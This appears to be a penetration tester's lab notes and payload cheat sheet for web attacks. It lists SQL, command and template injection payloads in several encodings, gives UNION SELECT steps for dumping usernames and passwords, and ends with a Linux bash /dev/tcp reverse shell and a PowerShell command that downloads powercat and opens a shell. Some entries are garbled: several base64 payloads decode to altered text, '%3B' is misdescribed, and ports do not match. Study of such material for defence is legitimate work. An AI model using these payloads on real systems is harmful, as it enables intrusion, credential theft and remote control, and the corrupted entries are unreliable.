Check for sql for websockets also

Identify:
```# Non-Encoded Payloads
' OR '1'='1
'--
' OR 'a'='a'--
' UNION SELECT NULL,NULL--
' UNION SELECT 1,@@version--
' UNION SELECT 1,database()--
' AND 1=(SELECT 1/0)--
' AND 1=CONVERT(int, (SELECT @@version))--
' AND '1'='1'--
' AND '1'='2'--
;ls
|ls
;id
|id
;cat /etc/passwd
|cat /etc/passwd
;ping -c 4 127.0.0.1
;$(cat /etc/passwd)
|$(
{{7*7}}
{{7*'7'}}
${7*7}
{{config.items()}}
{{''.__class__.__mro__[1].__subclasses__()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{''.join.__class__.__mro__[1].__subclasses__()[59]('ls')}}
{{''.__class__.__mro__[1].__subclasses__()[59]('cat /etc/passwd')}}
'|ls;{{7*7}}
' UNION SELECT NULL,@@version--|id;{{config.items()}}

# URL Encoded Payloads
%27%20OR%20%271%27%3D%271
%27-- 
%27%20UNION%20SELECT%20NULL%2CNULL--
%27%20UNION%20SELECT%201%2C@@version--
%27%20AND%201%3D%28SELECT%201%2F0%29--
%27%20AND%20%271%27%3D%271%27--
%3Bls
%7Cls
%3Bid
%7Cid
%3Bcat%20%2Fetc%2Fpasswd
%7Ccat%20%2Fetc%2Fpasswd
%3Bping%20-c%204%20127.0.0.1
%3B%24%28cat%20%2Fetc%2Fpasswd%29
%7C%24%28id%29
%7B%7B7*7%7D%7D
%7B%7B7*%277%27%7D%7D
%24%7B7*7%7D
%7B%7Bconfig.items%28%29%7D%7D
%7B%7B%27%27.__class__.__mro__%5B1%5D.__subclasses__%28%29%7D%7D
%7B%7Brequest.application.__globals__.__builtins__.__import__%28%27os%27%29.popen%28%27id%27%29.read%28%29%7D%7D
%7B%7B%27%27.join.__class__.__mro__%5B1%5D.__subclasses__%28%29%5B59%5D%28%27ls%27%29%7D%7D
%7B%7B%27%27.__class__.__mro__%5B1%5D.__subclasses__%28%29%5B59%5D%28%27cat%20%2Fetc%2Fpasswd%27%29%7D%7D

# Double URL Encoded Payloads
%2527%2520OR%2520%25271%2527%253D%25271
%2527-- 
%2527%2520UNION%2520SELECT%2520NULL%252CNULL--
%2527%2520UNION%2520SELECT%25201%252C@@version--
%2527%2520AND%25201%253D%2528SELECT%25201%252F0%2529--
%2527%2520AND%2520%25271%2527%253D%25271%2527--
%253Bls
%257Cls
%253Bid
%257Cid
%253Bcat%2520%252Fetc%252Fpasswd
%257Ccat%2520%252Fetc%252Fpasswd
%253Bping%2520-c%25204%2520127.0.0.1
%253B%2524%2528cat%2520%252Fetc%252Fpasswd%2529
%257C%2524%2528id%2529
%257B%257B7*7%257D%257D
%257B%257B7*%25277%2527%257D%257D
%2524%257B7*7%257D
%257B%257Bconfig.items%2528%2529%257D%257D
%257B%257B%2527%2527.__class__.__mro__%255B1%255D.__subclasses__%2528%2529%257D%257D
%257B%257Brequest.application.__globals__.__builtins__.__import__%2528%2527os%2527%2529.popen%2528%2527id%2527%2529.read%2528%2529%257D%257D
%257B%257B%2527%2527.join.__class__.__mro__%255B1%255D.__subclasses__%2528%2529%255B59%255D%2528%2527ls%2527%2529%257D%257D
%257B%257B%2527%2527.__class__.__mro__%255B1%255D.__subclasses__%2528%2529%255B59%255D%2528%2527cat%2520%252Fetc%252Fpasswd%2527%2529%257D%257D

# Base64 Encoded Payloads
JyBPUiAnMSc9JzE=
Jy0t 
JyBVUklPTiBTRUxFQ1QgTlVMTCxOVUxMLS0=
JyBVUklPTiBTRUxFQ1QgMSxAQHZlcnNpb24tLQ==
JyBBTkQgMT0oU0VMRUNUIDEvMCktLQ==
JyBBTkQgJzEnPScxJy0t
O2xz
fGxz
O2lk
fGlk
O2NhdCAvZXRjL3Bhc3N3ZA==
fGNhdCAvZXRjL3Bhc3N3ZA==
O3BpbmctYyA0IDEyNy4wLjAuMQ==
OyQoY2F0IC9ldGMvcGFzc3dkKQ==
fCQoaWQp
e3s3KjZ9fQ==
e3s3Kid7fX0=
JHs3KjZ9
e3tjb25maWcuaXRlbXMoKX19
e3snJy5fX2NsYXNzX18uX21yb19fWzFdLl9fc3ViY2xhc3Nlc19fKCl9fQ==
e3tyZXF1ZXN0LmFwcGxpY2F0aW9uLl9fZ2xvYmFsc19fLl9fYnVpbHRpbnNfXy5fX2ltcG9ydF9fKCdvcicpLnBvcGVuKCdJZCcpLnJlYWQoKX19
e3snJy5qb2luLl9fY2xhc3NfX18uX21yb19fWzFdLl9fc3ViY2xhc3Nlc19fKClbNTldKCdscycpfX0=
e3snJy5fX2NsYXNzX18uX21yb19fWzFdLl9fc3ViY2xhc3Nlc19fKClbNTldKCdjYXQgL2V0Yy9wYXNzd2QnKX19

```

After finding trigger,

1. Understand which db, version ```### **Confirm Database Type**

Test database type by using simple time delays:

- **MySQL:**
    
    plaintext
    
    Copy code
    
    `email=' OR 1=1 AND SLEEP(5)-- -&password=`
    
- **PostgreSQL:**
    
    plaintext
    
    Copy code
    
    `email=' OR 1=1 AND pg_sleep(5)-- -&password=`
    
- **MSSQL:**
    
    plaintext
    
    Copy code
    
    `email=' OR 1=1 AND WAITFOR DELAY '0:0:5'-- -&password=

2. Comment out 

3.  ### **How Does `UNION SELECT` Work?**

1. **Combining Results:**
    
    - The `UNION` keyword combines the results of two `SELECT` statements.
    - For example:
        
        sql
        
        Copy code
        
        `SELECT id, name FROM users UNION SELECT id, title FROM posts;`
        
        This combines rows from both queries into one result set.
2. **Column Count Matching:**
    
    - Both `SELECT` queries must have the **same number of columns**.
    - The data types of the columns should also be compatible (e.g., you cannot combine text with numbers unless casting is allowed).
3. **Exploitation in SQL Injection:**
    
    - Attackers exploit this feature by injecting `UNION SELECT` payloads into vulnerable SQL queries.
    - For instance, if the original query is:
        
        sql
        
        Copy code
        
        `SELECT id, email, password FROM users WHERE email = 'input' AND password = 'input';`
        
        An attacker might inject:
        
        sql
        
        Copy code
        
        `' UNION SELECT 1,2,3,4-- -`
        
        This tricks the application into combining the attacker's query with the original query.

---

### **Steps in Exploitation Using `UNION SELECT`**

#### **Step 1: Test the Number of Columns**

Attackers must match the number of columns in the original query. To do this, they inject queries like:

sql

Copy code

`' UNION SELECT 1-- - ' UNION SELECT 1,2-- - ' UNION SELECT 1,2,3-- - ' UNION SELECT 1,2,3,4-- -`

They observe the application's response to determine when it stops throwing errors, indicating the correct column count.

---

#### **Step 2: Identify Reflected Columns**

Once the number of columns is identified, attackers test which columns are reflected in the application's output:

sql

Copy code

`' UNION SELECT 1,'a','b','c'-- -`

If the response includes `"c"`, the fourth column is displayed, and attackers place their payloads in that column.

---

#### **Step 3: Inject Data to Retrieve Information**

Attackers use `UNION SELECT` to inject queries that retrieve sensitive information. Examples include:

- **Enumerate Databases:**
    
    sql
    
    Copy code
    
    `' UNION SELECT 1,2,3,schema_name FROM information_schema.schemata-- -`
    
- **List Tables:**
    
    sql
    
    Copy code
    
    `' UNION SELECT 1,2,3,table_name FROM information_schema.tables WHERE table_schema='[MAIN]'-- -`
    
CHANGE MAIN TO THE DATABASE
- **List Columns in a Table:**
    
    sql
    
    Copy code
    
    `' UNION SELECT 1,2,3,column_name FROM information_schema.columns WHERE table_name='users'-- -`
    CHANGE USERS TO THE TABLE
- **Dump Data:**
    
    sql
    
    Copy code
    
    `' UNION SELECT 1,2,3,CONCAT(username, ':', password) FROM users-- -`
    CHANGE COLUMNS YOU WANT, TO THAT PRESENT

---

### **Key Points to Remember**

1. **The Number of Columns Must Match:** If the original query has 4 columns, the `UNION SELECT` query must also have 4 columns.
    
2. **Data Types Must Be Compatible:** Each column in the `UNION SELECT` must match the expected data type in the original query (e.g., strings for text fields, integers for numeric fields).
    
3. **Result Set Is Combined:** The database combines the rows from the original query and the attacker's injected query, and the application displays the results.
    
4. **Control Over Application Output:** Attackers can manipulate what the application displays by controlling the values in their injected query.


https://www.acunetix.com/blog/articles/exploiting-sql-injection-example/



### SSTI

1. After initial payload `{{7*7}}`

2. Try `{{ namespace.__init__.__globals__.os.popen('id').read() }}`

3.  `{{ namespace.__init__.__globals__.os.popen('bash -c "bash -i >& /dev/tcp/192.168.45.210/4444 0>&1"').read() }}`

### PoC

1. Create/Edit a URL watch item
2. Under _Notifications_ tab insert this payload:

```python
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

[![Screenshot from 2024-04-19 15-46-04](https://private-user-images.githubusercontent.com/35783570/323981584-b6a5779f-fd1e-4708-9b2d-21cb97f0bb4f.png?jwt=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJnaXRodWIuY29tIiwiYXVkIjoicmF3LmdpdGh1YnVzZXJjb250ZW50LmNvbSIsImtleSI6ImtleTUiLCJleHAiOjE3NDYwOTU4MjMsIm5iZiI6MTc0NjA5NTUyMywicGF0aCI6Ii8zNTc4MzU3MC8zMjM5ODE1ODQtYjZhNTc3OWYtZmQxZS00NzA4LTliMmQtMjFjYjk3ZjBiYjRmLnBuZz9YLUFtei1BbGdvcml0aG09QVdTNC1ITUFDLVNIQTI1NiZYLUFtei1DcmVkZW50aWFsPUFLSUFWQ09EWUxTQTUzUFFLNFpBJTJGMjAyNTA1MDElMkZ1cy1lYXN0LTElMkZzMyUyRmF3czRfcmVxdWVzdCZYLUFtei1EYXRlPTIwMjUwNTAxVDEwMzIwM1omWC1BbXotRXhwaXJlcz0zMDAmWC1BbXotU2lnbmF0dXJlPWY4NmVjYjMyOTI0OWQwYWMzNmMxZTExNTQ5ZTc0OTQ2ZThjNTVmNmRjNTkwMjQyYmJmYjJiOTViMjVlZjY1NTgmWC1BbXotU2lnbmVkSGVhZGVycz1ob3N0In0.eJGTe652BVIANhGc3tyqsBfiNsoGRTx2UzDWoJNcuPk)](https://private-user-images.githubusercontent.com/35783570/323981584-b6a5779f-fd1e-4708-9b2d-21cb97f0bb4f.png?jwt=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJnaXRodWIuY29tIiwiYXVkIjoicmF3LmdpdGh1YnVzZXJjb250ZW50LmNvbSIsImtleSI6ImtleTUiLCJleHAiOjE3NDYwOTU4MjMsIm5iZiI6MTc0NjA5NTUyMywicGF0aCI6Ii8zNTc4MzU3MC8zMjM5ODE1ODQtYjZhNTc3OWYtZmQxZS00NzA4LTliMmQtMjFjYjk3ZjBiYjRmLnBuZz9YLUFtei1BbGdvcml0aG09QVdTNC1ITUFDLVNIQTI1NiZYLUFtei1DcmVkZW50aWFsPUFLSUFWQ09EWUxTQTUzUFFLNFpBJTJGMjAyNTA1MDElMkZ1cy1lYXN0LTElMkZzMyUyRmF3czRfcmVxdWVzdCZYLUFtei1EYXRlPTIwMjUwNTAxVDEwMzIwM1omWC1BbXotRXhwaXJlcz0zMDAmWC1BbXotU2lnbmF0dXJlPWY4NmVjYjMyOTI0OWQwYWMzNmMxZTExNTQ5ZTc0OTQ2ZThjNTVmNmRjNTkwMjQyYmJmYjJiOTViMjVlZjY1NTgmWC1BbXotU2lnbmVkSGVhZGVycz1ob3N0In0.eJGTe652BVIANhGc3tyqsBfiNsoGRTx2UzDWoJNcuPk)

3. See Telegram (or other supported messaging app) notification

[![Screenshot from 2024-04-19 16-02-12](https://private-user-images.githubusercontent.com/35783570/323986418-20877919-d6fe-49f1-bbd2-586e900207f1.png?jwt=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJnaXRodWIuY29tIiwiYXVkIjoicmF3LmdpdGh1YnVzZXJjb250ZW50LmNvbSIsImtleSI6ImtleTUiLCJleHAiOjE3NDYwOTU4MjMsIm5iZiI6MTc0NjA5NTUyMywicGF0aCI6Ii8zNTc4MzU3MC8zMjM5ODY0MTgtMjA4Nzc5MTktZDZmZS00OWYxLWJiZDItNTg2ZTkwMDIwN2YxLnBuZz9YLUFtei1BbGdvcml0aG09QVdTNC1ITUFDLVNIQTI1NiZYLUFtei1DcmVkZW50aWFsPUFLSUFWQ09EWUxTQTUzUFFLNFpBJTJGMjAyNTA1MDElMkZ1cy1lYXN0LTElMkZzMyUyRmF3czRfcmVxdWVzdCZYLUFtei1EYXRlPTIwMjUwNTAxVDEwMzIwM1omWC1BbXotRXhwaXJlcz0zMDAmWC1BbXotU2lnbmF0dXJlPWY0NjNlZmIzMTJlNWM0YTM0ZTVkYmYwMmZhN2FkYmViZDM2YmUyY2FjNDFmNGU2N2ZkZmU3OTM3ZjZjNTA3ZjgmWC1BbXotU2lnbmVkSGVhZGVycz1ob3N0In0.bgh-PQ8lr3wqGpLzNs5e1lXvADnlQ09-gY3rSjOFDkU)](https://private-user-images.githubusercontent.com/35783570/323986418-20877919-d6fe-49f1-bbd2-586e900207f1.png?jwt=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJnaXRodWIuY29tIiwiYXVkIjoicmF3LmdpdGh1YnVzZXJjb250ZW50LmNvbSIsImtleSI6ImtleTUiLCJleHAiOjE3NDYwOTU4MjMsIm5iZiI6MTc0NjA5NTUyMywicGF0aCI6Ii8zNTc4MzU3MC8zMjM5ODY0MTgtMjA4Nzc5MTktZDZmZS00OWYxLWJiZDItNTg2ZTkwMDIwN2YxLnBuZz9YLUFtei1BbGdvcml0aG09QVdTNC1ITUFDLVNIQTI1NiZYLUFtei1DcmVkZW50aWFsPUFLSUFWQ09EWUxTQTUzUFFLNFpBJTJGMjAyNTA1MDElMkZ1cy1lYXN0LTElMkZzMyUyRmF3czRfcmVxdWVzdCZYLUFtei1EYXRlPTIwMjUwNTAxVDEwMzIwM1omWC1BbXotRXhwaXJlcz0zMDAmWC1BbXotU2lnbmF0dXJlPWY0NjNlZmIzMTJlNWM0YTM0ZTVkYmYwMmZhN2FkYmViZDM2YmUyY2FjNDFmNGU2N2ZkZmU3OTM3ZjZjNTA3ZjgmWC1BbXotU2lnbmVkSGVhZGVycz1ob3N0In0.bgh-PQ8lr3wqGpLzNs5e1lXvADnlQ09-gY3rSjOFDkU)



## 9.4.1 OS Command Injection

### 🧠 Concept

- Web apps often interact with the OS to execute commands.
    
- **Secure method**: use **prepared commands/APIs** (no user input allowed).
    
- **Insecure method**: accept **user input**, attempt to sanitize — leads to **Command Injection** if filtering is weak/incomplete.
    

---

### 🔍 Application Context

- **Target**: "Mountain Vaults" web app on `http://192.168.50.189:8000`
    
- Feature: clones Git repos using input box (e.g., `git clone https://github.com/offsec/exploitdb`)
    
- App **displays the executed command** and output => potential injection vector.
    

---

### 🧪 Step-by-Step Exploitation

#### 🧾 1. Detect Input Parameter

- Observed POST request using `Archive` parameter.
    

```http
POST /archive
Archive=git clone https://github.com/offsec/exploitdb
```

#### ⚠️ 2. Try Simple Injection

```bash
curl -X POST --data 'Archive=ipconfig' http://192.168.50.189:8000/archive
# Output: Command Injection detected.
```

#### ✅ 3. Test Safe Command

```bash
curl -X POST --data 'Archive=git' http://192.168.50.189:8000/archive
```

- Returned Git help output.
    

```bash
curl -X POST --data 'Archive=git version' http://192.168.50.189:8000/archive
# Output: git version 2.35.1.windows.2 => Target is Windows
```

---

### 🚨 4. Inject OS Commands

Use URL-encoded delimiter to chain commands:

```bash
curl -X POST --data 'Archive=git%3Bipconfig' http://192.168.50.189:8000/archive
```

%3B is :

#### 🧪 Determine Shell Type

Inject:

```powershell
(dir 2>&1 *`|echo CMD);&<# rem #>echo PowerShell
```

Encoded:

```bash
curl -X POST --data 'Archive=git%3B(dir%202%3E%261%20*%60%7Cecho%20CMD)%3B%26%3C%23%20rem%20%23%3Eecho%20PowerShell' http://192.168.50.189:8000/archive
# Output: PowerShell => We are in PowerShell environment
```

---

### 🎯 5. Achieve RCE with Powercat

#### 🔧 Setup:

```bash
cp /usr/share/powershell-empire/empire/server/data/module_source/management/powercat.ps1 .
python3 -m http.server 80
```

#### 🖥️ Start Netcat listener:

```bash
nc -nvlp 4444
```

#### 🔁 Inject reverse shell command:

```powershell
IEX (New-Object System.Net.Webclient).DownloadString("http://192.168.45.208:8081/powercat.ps1");powercat -c 192.168.45.208 -p 6666 -e powershell
```

Encoded:

```bash
curl -X POST --data 'Archive=git%3BIEX%20(New-Object%20System.Net.Webclient).DownloadString(%22http%3A%2F%2F192.168.45.208%3B8081%2Fpowercat.ps1%22)%3Bpowercat%20-c%20192.168.45.208%20-p%204444%20-e%20powershell' http://192.168.50.189:8000/archive
```

---

### ✅ Result

- GET request is logged in web server for `powercat.ps1`
    
- Netcat listener receives reverse shell:
    

```powershell
PS C:\Users\Administrator\Documents\meteor>
```

---

### 🔐 Summary

- Web input that is executed without proper sanitization leads to OS Command Injection.
    **IMP**
- **Use `;`, `&&`, `|` etc. to chain commands.**
    
- URL encode payloads to bypass naive filters.
    
- Understand execution environment (CMD/PowerShell/Linux Shell) to craft proper payloads.
    
- Achieve reverse shell using tools like Powercat or native shell features.
    

> ⚠️ Real-world systems often include WAFs or command sanitization — always validate execution context first.